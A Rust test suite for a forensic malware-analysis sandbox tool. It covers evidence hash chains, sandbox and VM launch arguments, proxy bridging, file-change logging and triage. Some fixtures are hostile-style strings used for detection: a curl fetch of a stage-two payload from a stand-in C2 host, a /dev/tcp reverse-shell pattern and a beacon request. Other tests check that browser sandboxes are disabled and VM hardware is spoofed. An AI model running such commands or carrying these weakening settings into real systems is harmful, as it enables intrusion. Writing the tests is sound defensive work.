use tempfile::tempdir;
use volt::core::case::Case;
use volt::evidence::{EvidenceVault, HashChain};
use volt::hwgen::HardwareProfile;
use volt::utils::crypto::sha256_bytes;

#[test]
fn test_case_init_and_genesis() {
    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    let case = Case::init(
        tmp.path(),
        "CASE-TEST-001",
        "AgentSmith",
        &profile.name,
        "forensics",
        Some("DOJ-Cyber".to_string()),
        Some("WARRANT-2026-99A".to_string()),
        Some("EVID-001".to_string()),
        Some("none".to_string()),
    )
    .unwrap();

    assert_eq!(case.metadata.case_name, "CASE-TEST-001");
    assert_eq!(case.metadata.investigator, "AgentSmith");

    let vault = EvidenceVault::open(&case).unwrap();
    let tip = vault.chain.current_tip();
    assert_eq!(tip.len(), 64);
}

#[test]
fn test_hashchain_tamper_detection() {
    let tmp = tempdir().unwrap();
    let chain_path = tmp.path().join("chain.jsonl");

    let chain = HashChain::open_or_init(&chain_path, "genesis_seed_123").unwrap();
    chain
        .append("CMD", &sha256_bytes(b"nmap -sS 10.0.0.1"))
        .unwrap();
    chain
        .append("PCAP", &sha256_bytes(b"packet_data_chunk"))
        .unwrap();
    chain
        .append("SCREENSHOT", &sha256_bytes(b"screenshot_png_bytes"))
        .unwrap();

    // Verify intact chain
    let count = HashChain::verify_file(&chain_path).unwrap();
    assert_eq!(count, 4); // Genesis + 3 events

    // Tamper with chain file (modify an event type or hash byte)
    let content = std::fs::read_to_string(&chain_path).unwrap();
    let tampered = content.replacen("\"CMD\"", "\"TAMPERED\"", 1);
    assert_ne!(
        content, tampered,
        "String replacement must have altered content"
    );
    std::fs::write(&chain_path, tampered).unwrap();

    // Verification MUST FAIL
    let result = HashChain::verify_file(&chain_path);
    assert!(
        result.is_err(),
        "Verification should have caught tampering!"
    );
}

#[test]
fn test_hardware_spoof_tree() {
    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::dell_latitude();
    let spoof_dir = tmp.path().join("spoof");

    profile.write_spoof_tree(&spoof_dir).unwrap();

    let product_name =
        std::fs::read_to_string(spoof_dir.join("sys/class/dmi/id/product_name")).unwrap();
    assert_eq!(product_name.trim(), "Latitude 5520");

    let hostname = std::fs::read_to_string(spoof_dir.join("etc/hostname")).unwrap();
    assert!(hostname.trim().starts_with("DESKTOP-"));

    let hosts = std::fs::read_to_string(spoof_dir.join("etc/hosts")).unwrap();
    assert!(hosts.contains("localhost"));
    assert!(hosts.contains(&hostname.trim()));
}

#[test]
fn test_sandbox_gui_and_fontconfig_mounts() {
    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    let mounts = volt::sandbox::SandboxMounts::prepare(tmp.path(), &profile).unwrap();
    let launcher = volt::sandbox::SandboxLauncher::new(tmp.path(), profile);
    let args = launcher.build_bwrap_args(&mounts, None);

    // Verify Fontconfig configuration is mounted
    assert!(args.iter().any(|a| a == "/etc/fonts"));
    assert!(args.iter().any(|a| a == "/var/cache/fontconfig"));

    // Verify POSIX shared memory and X11 unix sockets
    assert!(args.iter().any(|a| a == "/dev/shm"));
    assert!(args.iter().any(|a| a == "/tmp/.X11-unix"));

    // Verify browser nested-sandbox overrides
    assert!(args.iter().any(|a| a == "MOZ_DISABLE_CONTENT_SANDBOX"));
    assert!(args.iter().any(|a| a == "MOZ_DISABLE_SANDBOX"));
    assert!(args.iter().any(|a| a == "ELECTRON_DISABLE_SANDBOX"));
    assert!(args.iter().any(|a| a == "NO_AT_SPI_BUS"));
    assert!(args.iter().any(|a| a == "SESSION_MANAGER"));
    assert!(args.iter().any(|a| a == "/opt"));

    // Verify application shims were generated and made executable
    let shim_firefox = tmp.path().join("shims/bin/firefox");
    assert!(shim_firefox.exists());
    let shim_content = std::fs::read_to_string(&shim_firefox).unwrap();
    assert!(shim_content.contains("MOZ_DISABLE_CONTENT_SANDBOX=1"));

    let shim_chrome = tmp.path().join("shims/bin/google-chrome");
    assert!(shim_chrome.exists());
    let shim_chromium = tmp.path().join("shims/bin/chromium");
    assert!(shim_chromium.exists());
    let shim_brave = tmp.path().join("shims/bin/brave");
    assert!(shim_brave.exists());
    let shim_code = tmp.path().join("shims/bin/code");
    assert!(shim_code.exists());

    // Verify network tool shims (nmap, ping, masscan)
    assert!(args.iter().any(|a| a == "VOLT_RAW_SOCKETS"));
    let shim_nmap = tmp.path().join("shims/bin/nmap");
    assert!(shim_nmap.exists());
    let nmap_content = std::fs::read_to_string(&shim_nmap).unwrap();
    assert!(nmap_content.contains("--unprivileged"));

    let shim_ping = tmp.path().join("shims/bin/ping");
    assert!(shim_ping.exists());
    let shim_masscan = tmp.path().join("shims/bin/masscan");
    assert!(shim_masscan.exists());

    // Verify privilege escalation & package guidance shims
    assert!(tmp.path().join("shims/bin/sudo").exists());
    assert!(tmp.path().join("shims/bin/su").exists());
    assert!(tmp.path().join("shims/bin/doas").exists());
    assert!(tmp.path().join("shims/bin/pkexec").exists());
    assert!(tmp.path().join("shims/bin/apt").exists());

    // Verify environment sharing shims and storage
    assert!(tmp.path().join("shims/bin/volt-env").exists());
    assert!(tmp.path().join("shims/bin/env-share").exists());
    assert!(tmp.path().join("overlay/upper/.volt_env").exists());

    // Verify scratch mounts
    assert!(args.iter().any(|a| a == "/var/tmp"));
    assert!(args.iter().any(|a| a == "/run/lock"));
}

#[test]
fn test_report_with_short_payload_hashes() {
    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    let case = Case::init(
        tmp.path(),
        "REPORT-TEST-001",
        "InvestigatorAlice",
        &profile.name,
        "forensics",
        None,
        None,
        None,
        Some("none".to_string()),
    )
    .unwrap();

    let vault = EvidenceVault::open(&case).unwrap();
    // Append events with varying payload lengths, including short ones (< 16 chars)
    vault
        .record_event(
            "SESSION_START",
            "full_64_character_sha256_genesis_hash_placeholder_1234567890abcdef",
        )
        .unwrap();
    vault.record_event("SESSION_END", "exit_code:1").unwrap(); // length 11 — previously panicked!
    vault.record_event("CUSTOM_SHORT", "abc").unwrap(); // length 3
    vault.record_event("EMPTY_EVENT", "").unwrap(); // length 0

    let tip = vault.chain.current_tip();
    let manifest = volt::evidence::EvidenceManifest::build(
        &case.dir,
        &case.metadata.case_name,
        &case.metadata.investigator,
        &case.metadata.hardware_profile,
        &tip,
    )
    .unwrap();

    // Must not panic on short payload strings
    let report = volt::evidence::ReportGenerator::generate_markdown(&case, &manifest).unwrap();
    assert!(report.contains("REPORT-TEST-001"));
    assert!(report.contains("exit_code:1"));
    assert!(report.contains("CUSTOM_SHORT"));
}

#[test]
fn test_default_cases_dir_tilde_expansion() {
    let home = std::env::var("HOME").unwrap_or_else(|_| "/tmp".to_string());
    let default_dir = volt::core::config::default_case_dir();
    assert_eq!(default_dir, std::path::PathBuf::from(home).join(".cases"));

    let expanded = volt::core::config::expand_tilde("~/.cases/test-case");
    assert!(!expanded.to_string_lossy().starts_with("~"));
    assert!(expanded.to_string_lossy().ends_with(".cases/test-case"));
}

#[test]
fn test_sudo_user_case_resolution() {
    std::env::set_var("SUDO_USER", "testuser");
    let path = volt::core::config::expand_tilde("~/.cases/test");
    assert!(path.to_string_lossy().contains(".cases/test"));
    std::env::remove_var("SUDO_USER");
}

#[test]
fn test_proxy_config_parsing() {
    use volt::network::ProxyConfig;

    assert_eq!(ProxyConfig::parse("none").unwrap(), None);
    assert_eq!(ProxyConfig::parse("NONE").unwrap(), None);
    assert_eq!(ProxyConfig::parse("").unwrap(), None);
    assert_eq!(ProxyConfig::parse("system").unwrap(), None);

    let socks = ProxyConfig::parse("socks5h://127.0.0.1:9050")
        .unwrap()
        .unwrap();
    assert_eq!(socks.scheme, "socks5h");
    assert_eq!(socks.host, "127.0.0.1");
    assert_eq!(socks.port, 9050);
    assert_eq!(socks.local_port(), 9050);
    assert_eq!(socks.local_proxy_url(), "socks5h://127.0.0.1:9050");

    let http_auth = ProxyConfig::parse("http://alice:secret@10.0.0.5:8080/")
        .unwrap()
        .unwrap();
    assert_eq!(http_auth.scheme, "http");
    assert_eq!(http_auth.auth.as_deref(), Some("alice:secret"));
    assert_eq!(http_auth.host, "10.0.0.5");
    assert_eq!(http_auth.port, 8080);
    assert_eq!(
        http_auth.local_proxy_url(),
        "http://alice:secret@127.0.0.1:8080"
    );

    let low_port = ProxyConfig::parse("http://192.168.1.2:80").unwrap().unwrap();
    assert_eq!(low_port.port, 80);
    assert_eq!(low_port.local_port(), 18080);
    assert_eq!(low_port.local_proxy_url(), "http://127.0.0.1:18080");

    let bare = ProxyConfig::parse("127.0.0.1:1080").unwrap().unwrap();
    assert_eq!(bare.scheme, "socks5h");
    assert_eq!(bare.port, 1080);

    assert!(ProxyConfig::parse("ftp://127.0.0.1:21").is_err());
    assert!(ProxyConfig::parse("http://127.0.0.1:0").is_err());
    assert!(ProxyConfig::parse("http://127.0.0.1").is_err());
}

#[test]
fn test_sandbox_proxy_vs_system_network_isolation() {
    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    let mounts = volt::sandbox::SandboxMounts::prepare(tmp.path(), &profile).unwrap();

    // 1. Proxy = none -> system network (no proxy bridge, no resolv.conf mask)
    let launcher_sys = volt::sandbox::SandboxLauncher::new(tmp.path(), profile.clone())
        .with_proxy("none");
    let args_sys = launcher_sys.build_bwrap_args(&mounts, None);
    assert!(!args_sys.iter().any(|a| a == "/run/volt-proxy"));
    assert!(!args_sys.iter().any(|a| a == "/volt-shims/volt-proxy-entry.sh"));
    assert!(!args_sys.iter().any(|a| a == "VOLT_PROXY"));
    if !nix::unistd::geteuid().is_root() {
        assert!(args_sys.iter().any(|a| a == "--share-net"));
    } else {
        assert!(!args_sys.iter().any(|a| a == "--unshare-net"));
    }

    // 2. Proxy = http://127.0.0.1:8080 -> isolated network (no host interfaces) + proxy bridge
    let launcher_proxy = volt::sandbox::SandboxLauncher::new(tmp.path(), profile)
        .with_proxy("http://127.0.0.1:8080");
    let args_proxy = launcher_proxy.build_bwrap_args(&mounts, None);
    assert!(!args_proxy.iter().any(|a| a == "--share-net"));
    if nix::unistd::geteuid().is_root() {
        assert!(args_proxy.iter().any(|a| a == "--unshare-net"));
    }
    assert!(args_proxy.iter().any(|a| a == "/run/volt-proxy"));
    assert!(args_proxy.iter().any(|a| a == "/volt-shims/volt-proxy-entry.sh"));
    assert!(args_proxy.iter().any(|a| a == "HTTP_PROXY"));
    assert!(args_proxy.iter().any(|a| a == "HTTPS_PROXY"));
    assert!(args_proxy.iter().any(|a| a == "ALL_PROXY"));
    assert!(args_proxy.iter().any(|a| a == "http://127.0.0.1:8080"));
    assert!(args_proxy.windows(2).any(|w| w[0] == "/dev/null" && w[1] == "/etc/resolv.conf"));

    // Proxy shims exist
    assert!(tmp.path().join("shims/bin/volt-proxy-bridge").exists());
    assert!(tmp.path().join("shims/bin/volt-proxy-entry.sh").exists());
    assert!(!tmp.path().join("shims/bin/volt-tor-bridge").exists());
    assert!(!tmp.path().join("shims/bin/volt-tor-entry.sh").exists());
}

#[tokio::test]
async fn test_proxy_manager_unix_to_tcp_bridge() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::{TcpListener, UnixStream};
    use volt::network::{ProxyConfig, ProxyManager};

    // Start a mock upstream TCP echo server
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        loop {
            if let Ok((mut sock, _)) = listener.accept().await {
                tokio::spawn(async move {
                    let mut buf = [0u8; 64];
                    if let Ok(n) = sock.read(&mut buf).await {
                        if n > 0 {
                            let _ = sock.write_all(&buf[..n]).await;
                        }
                    }
                });
            }
        }
    });

    let tmp = tempdir().unwrap();
    let cfg = ProxyConfig::parse(&format!("socks5h://127.0.0.1:{}", port))
        .unwrap()
        .unwrap();
    let mut pm = ProxyManager::new(tmp.path(), cfg);
    assert!(pm.is_upstream_reachable());

    let sock_path = pm.start_bridge().unwrap();
    assert!(sock_path.exists());

    // Connect through the Unix socket bridge and verify bidirectional relay
    let mut client = UnixStream::connect(&sock_path).await.unwrap();
    client.write_all(b"VOLT_PROXY_OK").await.unwrap();
    let mut resp = [0u8; 13];
    client.read_exact(&mut resp).await.unwrap();
    assert_eq!(&resp, b"VOLT_PROXY_OK");

    pm.stop();
    assert!(!sock_path.exists());
}

#[tokio::test]
async fn test_proxy_socks5_to_http_connect_translation() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::{TcpListener, UnixStream};
    use volt::network::{ProxyConfig, ProxyManager};

    // Mock upstream HTTP CONNECT proxy verifying Basic auth + tunnel forwarding
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        if let Ok((mut sock, _)) = listener.accept().await {
            let mut req_buf = Vec::new();
            let mut b = [0u8; 1];
            while sock.read_exact(&mut b).await.is_ok() {
                req_buf.push(b[0]);
                if req_buf.ends_with(b"\r\n\r\n") {
                    break;
                }
            }
            let req_str = String::from_utf8_lossy(&req_buf);
            assert!(req_str.starts_with("CONNECT example.com:443 HTTP/1.1"));
            assert!(req_str.contains("Proxy-Authorization: Basic "));
            sock.write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")
                .await
                .unwrap();
            let mut payload = [0u8; 4];
            if sock.read_exact(&mut payload).await.is_ok() && &payload == b"PING" {
                let _ = sock.write_all(b"PONG").await;
            }
        }
    });

    let tmp = tempdir().unwrap();
    let cfg = ProxyConfig::parse(&format!("http://alice:secret@127.0.0.1:{}", port))
        .unwrap()
        .unwrap();
    let mut pm = ProxyManager::new(tmp.path(), cfg);
    let sock_path = pm.start_bridge().unwrap();

    let mut client = UnixStream::connect(&sock_path).await.unwrap();
    // 1. SOCKS5 greeting (no auth)
    client.write_all(&[0x05, 0x01, 0x00]).await.unwrap();
    let mut greet_resp = [0u8; 2];
    client.read_exact(&mut greet_resp).await.unwrap();
    assert_eq!(greet_resp, [0x05, 0x00]);

    // 2. SOCKS5 CONNECT example.com:443 (ATYP=0x03 domain)
    let mut req = vec![0x05, 0x01, 0x00, 0x03, 11];
    req.extend_from_slice(b"example.com");
    req.extend_from_slice(&443u16.to_be_bytes());
    client.write_all(&req).await.unwrap();

    let mut rep = [0u8; 10];
    client.read_exact(&mut rep).await.unwrap();
    assert_eq!(rep[0], 0x05);
    assert_eq!(rep[1], 0x00); // succeeded

    // 3. Verify tunnel traffic through HTTP proxy
    client.write_all(b"PING").await.unwrap();
    let mut pong = [0u8; 4];
    client.read_exact(&mut pong).await.unwrap();
    assert_eq!(&pong, b"PONG");

    pm.stop();
}

#[test]
fn test_filesystem_diff_records_file_changes() {
    use std::sync::Arc;
    use volt::sandbox::FilesystemDiff;

    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    let case = Case::init(
        tmp.path(),
        "DIFF-TEST-001",
        "Analyst",
        &profile.name,
        "malware",
        None,
        None,
        None,
        Some("none".to_string()),
    )
    .unwrap();

    let upper = case.overlay_upper_dir();
    std::fs::write(upper.join("existing.txt"), b"original").unwrap();
    std::fs::write(upper.join("todelete.txt"), b"bye").unwrap();

    let diff = FilesystemDiff::snapshot_before(&case.dir).unwrap();

    std::fs::write(upper.join("dropped_payload.bin"), b"MZ_FAKE_PAYLOAD").unwrap();
    std::fs::write(upper.join("existing.txt"), b"modified_content_here").unwrap();
    std::fs::remove_file(upper.join("todelete.txt")).unwrap();

    let vault = Arc::new(EvidenceVault::open(&case).unwrap());
    let out_path = diff.diff_and_record(&case.evidence_dir(), vault).unwrap();
    assert!(out_path.exists());

    let content = std::fs::read_to_string(&out_path).unwrap();
    assert!(content.contains("\"created\""));
    assert!(content.contains("dropped_payload.bin"));
    assert!(content.contains("\"modified\""));
    assert!(content.contains("existing.txt"));
    assert!(content.contains("\"deleted\""));
    assert!(content.contains("todelete.txt"));
}

#[test]
fn test_seccomp_bpf_and_case_validation_and_html_report() {
    use volt::sandbox::seccomp;

    // 1. Seccomp BPF bytes + FD
    let bpf = seccomp::build_seccomp_bpf_bytes();
    assert!(!bpf.is_empty());
    assert_eq!(bpf.len() % 8, 0);
    let fd = seccomp::create_seccomp_fd().unwrap();
    assert!(fd.is_some());

    // 2. Case name traversal rejection
    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    assert!(Case::init(
        tmp.path(),
        "../../../etc",
        "Analyst",
        &profile.name,
        "forensics",
        None,
        None,
        None,
        None,
    )
    .is_err());

    // 3. Proper semantic HTML report generation
    let case = Case::init(
        tmp.path(),
        "HTML-TEST-001",
        "Analyst",
        &profile.name,
        "forensics",
        None,
        None,
        None,
        Some("socks5h://127.0.0.1:9050".to_string()),
    )
    .unwrap();
    let vault = EvidenceVault::open(&case).unwrap();
    let tip = vault.chain.current_tip();
    let manifest = volt::evidence::EvidenceManifest::build(
        &case.dir,
        &case.metadata.case_name,
        &case.metadata.investigator,
        &case.metadata.hardware_profile,
        &tip,
    )
    .unwrap();
    let html = volt::evidence::ReportGenerator::generate_html(&case, &manifest).unwrap();
    assert!(html.contains("<table>"));
    assert!(html.contains("<h1>"));
    assert!(!html.contains("<pre style='background:none"));
}

#[test]
fn test_sandbox_headless_ephemeral_and_cgroups() {
    use volt::sandbox::cgroups::{parse_size_bytes, ResourceLimits};

    assert_eq!(parse_size_bytes("512M").unwrap(), 512 * 1024 * 1024);
    assert_eq!(parse_size_bytes("2G").unwrap(), 2 * 1024 * 1024 * 1024);
    let limits = ResourceLimits {
        max_ram: Some("1G".to_string()),
        max_cpu: Some("100%".to_string()),
        max_pids: Some(64),
        timeout_secs: Some(300),
    };
    assert_eq!(limits.parsed_ram_bytes(), Some(1024 * 1024 * 1024));

    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::virtualbox();
    let mounts = volt::sandbox::SandboxMounts::prepare(tmp.path(), &profile).unwrap();
    let launcher = volt::sandbox::SandboxLauncher::new(tmp.path(), profile)
        .with_headless(true)
        .with_ephemeral(true);
    let args = launcher.build_bwrap_args(&mounts, None);

    assert!(!args.iter().any(|a| a == "/tmp/.X11-unix"));
    assert!(!args.iter().any(|a| a == "/dev/dri"));
    assert!(!args.iter().any(|a| a == "/run/dbus"));
    assert!(args.windows(2).any(|w| w[0] == "--tmpfs" && w[1] == "/root"));
}

#[test]
fn test_podman_image_sources_cdi_and_args() {
    use volt::backend::podman::{PodmanImageSource, PodmanLauncher, PodmanOptions};

    assert_eq!(
        PodmanImageSource::parse("docker.io/alpine:latest").unwrap(),
        PodmanImageSource::Registry("docker.io/alpine:latest".to_string())
    );
    assert_eq!(
        PodmanImageSource::parse("/tmp/alpine-rootfs.tar.xz").unwrap(),
        PodmanImageSource::XzArchive(std::path::PathBuf::from("/tmp/alpine-rootfs.tar.xz"))
    );
    assert_eq!(
        PodmanImageSource::parse("./kali.oci.tar").unwrap(),
        PodmanImageSource::TarArchive(std::path::PathBuf::from("./kali.oci.tar"))
    );

    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::dell_latitude();
    let mounts = volt::sandbox::SandboxMounts::prepare(tmp.path(), &profile).unwrap();
    let opts = PodmanOptions {
        cdi_devices: vec!["nvidia.com/gpu=all".to_string()],
        cdi_dirs: vec!["/etc/cdi".to_string()],
        headless: true,
        ephemeral: true,
        memory: Some("2g".to_string()),
        cpus: Some("2".to_string()),
        pids_limit: Some(128),
        timeout_secs: None,
    };
    let launcher = PodmanLauncher::new(
        "POD-01",
        tmp.path(),
        profile,
        "docker.io/alpine:latest".to_string(),
        opts,
    )
    .with_proxy("socks5h://127.0.0.1:9050");

    let args = launcher.build_run_args(&mounts, None);
    assert!(args.windows(2).any(|w| w[0] == "--device" && w[1] == "nvidia.com/gpu=all"));
    assert!(args.windows(2).any(|w| w[0] == "--cdi-spec-dir" && w[1] == "/etc/cdi"));
    assert!(args.iter().any(|a| a == "--cap-drop=ALL"));
    assert!(args.iter().any(|a| a == "--read-only"));
    assert!(args.iter().any(|a| a == "--network=none"));
    assert!(!args.iter().any(|a| a.contains(".X11-unix")));
}

#[test]
fn test_kvm_net_specs_smbios_qmp_filterdump() {
    use volt::backend::kvm::{KvmLauncher, KvmOptions, VmNetSpec};

    assert_eq!(VmNetSpec::parse("none").unwrap(), VmNetSpec::None);
    assert_eq!(VmNetSpec::parse("user").unwrap(), VmNetSpec::User);
    assert_eq!(VmNetSpec::parse("proxy").unwrap(), VmNetSpec::Proxy);
    assert_eq!(VmNetSpec::parse("switch:lab1").unwrap(), VmNetSpec::Switch("lab1".to_string()));
    assert_eq!(VmNetSpec::parse("br:br0").unwrap(), VmNetSpec::Bridge("br0".to_string()));
    assert_eq!(VmNetSpec::parse("bridge:volt-lab").unwrap(), VmNetSpec::Bridge("volt-lab".to_string()));
    assert_eq!(VmNetSpec::parse("tap:tap0").unwrap(), VmNetSpec::Tap("tap0".to_string()));

    let tmp = tempdir().unwrap();
    let profile = HardwareProfile::hp_elitedesk();
    let opts = KvmOptions {
        vcpus: 4,
        ram: "4096M".to_string(),
        snapshot: true,
        net_specs: vec![
            "switch:lab1".to_string(),
            "br:br0".to_string(),
            "tap:tap2".to_string(),
            "proxy".to_string(),
        ],
        ssh_port: Some(2222),
        ..Default::default()
    };
    let launcher = KvmLauncher::new(
        "KVM-LAB",
        tmp.path(),
        profile,
        Some(tmp.path().join("disk.qcow2")),
        opts,
    )
    .with_proxy("socks5h://127.0.0.1:9050");

    let args = launcher.build_qemu_args(Some(&tmp.path().join("vm/overlay.qcow2")), None, None).unwrap();
    let joined = args.join(" ");
    assert!(joined.contains("-smp 4"));
    assert!(joined.contains("-m 4096M"));
    assert!(joined.contains("-snapshot"));
    assert!(joined.contains("-smbios type=1"));
    assert!(joined.contains("stream,id=net0,addr.type=unix"));
    assert!(joined.contains("bridge,id=net1,br=br0"));
    assert!(joined.contains("tap,id=net2,ifname=tap2"));
    assert!(joined.contains("gw_net3.sock"));
    assert!(joined.contains("filter-dump,id=voltcap0"));
    assert!(joined.contains("qmp.sock,server,nowait"));
}

#[tokio::test]
async fn test_virtual_l2_switch_mac_learning_and_forwarding() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::UnixStream;
    use volt::network::switch::VirtualSwitch;

    let tmp = tempdir().unwrap();
    let sock_path = tmp.path().join("lab.sock");
    let pcap_path = tmp.path().join("switch.pcap");
    let mut sw = VirtualSwitch::with_socket_path("testlab", sock_path.clone());
    sw.start(Some(pcap_path.clone())).unwrap();

    let mut vm1 = UnixStream::connect(&sock_path).await.unwrap();
    let mut vm2 = UnixStream::connect(&sock_path).await.unwrap();

    // Fake Ethernet frame from VM1 (src AA:AA:AA:AA:AA:01 -> broadcast FF:FF:FF:FF:FF:FF)
    let mut frame = vec![0xffu8; 6];
    frame.extend_from_slice(&[0xaa, 0xaa, 0xaa, 0xaa, 0xaa, 0x01]);
    frame.extend_from_slice(&[0x08, 0x00, 0xde, 0xad, 0xbe, 0xef]);

    vm1.write_all(&(frame.len() as u32).to_be_bytes()).await.unwrap();
    vm1.write_all(&frame).await.unwrap();

    let mut len_buf = [0u8; 4];
    vm2.read_exact(&mut len_buf).await.unwrap();
    let recv_len = u32::from_be_bytes(len_buf) as usize;
    assert_eq!(recv_len, frame.len());
    let mut recv = vec![0u8; recv_len];
    vm2.read_exact(&mut recv).await.unwrap();
    assert_eq!(recv, frame);

    sw.stop();
    assert!(pcap_path.exists());
}

#[test]
fn test_triage_entropy_magic_and_iocs() {
    use volt::evidence::triage::{classify_magic, extract_iocs_from_text, shannon_entropy};
    use std::collections::BTreeSet;

    assert_eq!(classify_magic(b"\x7fELF\x02\x01"), "ELF binary");
    assert_eq!(classify_magic(b"MZ\x90\x00"), "PE/MZ Windows executable");
    assert!(shannon_entropy(b"AAAAAAAAAA") < 0.1);
    let pseudo_random: Vec<u8> = (0..=255).collect();
    assert!(shannon_entropy(&pseudo_random) > 7.9);

    let mut ips = BTreeSet::new();
    let mut urls = BTreeSet::new();
    extract_iocs_from_text("curl http://c2.evil.test:8080/stage2 from 45.33.32.156 and 127.0.0.1", &mut ips, &mut urls);
    assert!(ips.contains("45.33.32.156"));
    assert!(!ips.contains("127.0.0.1"));
    assert!(urls.contains("http://c2.evil.test:8080/stage2"));

    let yara_hits = volt::evidence::triage::scan_bytes_builtin_signatures(b"UPX! something /dev/tcp/1.2.3.4/4444");
    assert!(yara_hits.iter().any(|h| h.contains("UPX_Packer")));
    assert!(yara_hits.iter().any(|h| h.contains("ReverseShell_DevTcp")));
}

#[test]
fn test_preflight_backend_awareness_and_kvm_stealth() {
    use volt::backend::kvm::{KvmLauncher, KvmOptions};
    use volt::backend::podman::PodmanLauncher;
    use volt::backend::BackendKind;
    use volt::sandbox::Preflight;

    let tmp = tempdir().unwrap();
    // KVM and Podman preflight must NOT require bwrap (passes if backend tools installed, else cites backend binary)
    match Preflight::check_safety_for_backend(tmp.path(), &BackendKind::Kvm) {
        Ok(()) => {}
        Err(e) => {
            let msg = e.to_string();
            assert!(!msg.contains("bwrap"), "KVM preflight must not demand bwrap: {}", msg);
            assert!(msg.contains("qemu"), "Unexpected KVM preflight error: {}", msg);
        }
    }
    match Preflight::check_safety_for_backend(tmp.path(), &BackendKind::Podman) {
        Ok(()) => {}
        Err(e) => {
            let msg = e.to_string();
            assert!(!msg.contains("bwrap"), "Podman preflight must not demand bwrap: {}", msg);
            assert!(msg.contains("podman"), "Unexpected Podman preflight error: {}", msg);
        }
    }

    let profile = HardwareProfile::dell_latitude();
    let mounts = volt::sandbox::SandboxMounts::prepare(tmp.path(), &profile).unwrap();
    let klauncher = KvmLauncher::new(
        "STEALTH-01",
        tmp.path(),
        profile.clone(),
        Some(tmp.path().join("disk.qcow2")),
        KvmOptions {
            net_specs: vec!["sink".to_string()],
            ..Default::default()
        },
    );
    let _ = std::fs::create_dir_all(klauncher.transfer_dir());
    let qargs = klauncher.build_qemu_args(Some(&tmp.path().join("vm/overlay.qcow2")), None, None).unwrap();
    let qstr = qargs.join(" ");
    assert!(qstr.contains("-smbios type=0,vendor="));
    assert!(qstr.contains("-smbios type=2,manufacturer="));
    assert!(qstr.contains("-smbios type=3,manufacturer="));
    assert!(qstr.contains("mount_tag=volt_transfer"));
    assert!(qstr.contains("gw_net0.sock"));

    // Podman overrides entrypoint cleanly
    let plauncher = PodmanLauncher::new(
        "ALP-01",
        tmp.path(),
        profile,
        "docker.io/alpine:latest".to_string(),
        Default::default(),
    )
    .with_proxy("socks5h://127.0.0.1:9050");
    let pargs = plauncher.build_run_args(&mounts, None);
    assert!(pargs.iter().any(|a| a == "--entrypoint="));
}

#[tokio::test]
async fn test_fakenet_sink_http_response_and_log() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::UnixStream;
    use volt::network::FakeNetServer;

    let tmp = tempdir().unwrap();
    let mut srv = FakeNetServer::new(tmp.path());
    let sock = srv.start().unwrap();

    let mut client = UnixStream::connect(&sock).await.unwrap();
    client
        .write_all(b"GET /beacon HTTP/1.1\r\nHost: evil.c2.invalid\r\n\r\n")
        .await
        .unwrap();
    let mut buf = vec![0u8; 512];
    let n = client.read(&mut buf).await.unwrap();
    let resp = String::from_utf8_lossy(&buf[..n]);
    assert!(resp.contains("HTTP/1.1 200 OK"));
    assert!(resp.contains("volt-fakenet"));

    srv.stop();
    let log = std::fs::read_to_string(&srv.log_path).unwrap();
    assert!(log.contains("evil.c2.invalid"));
}
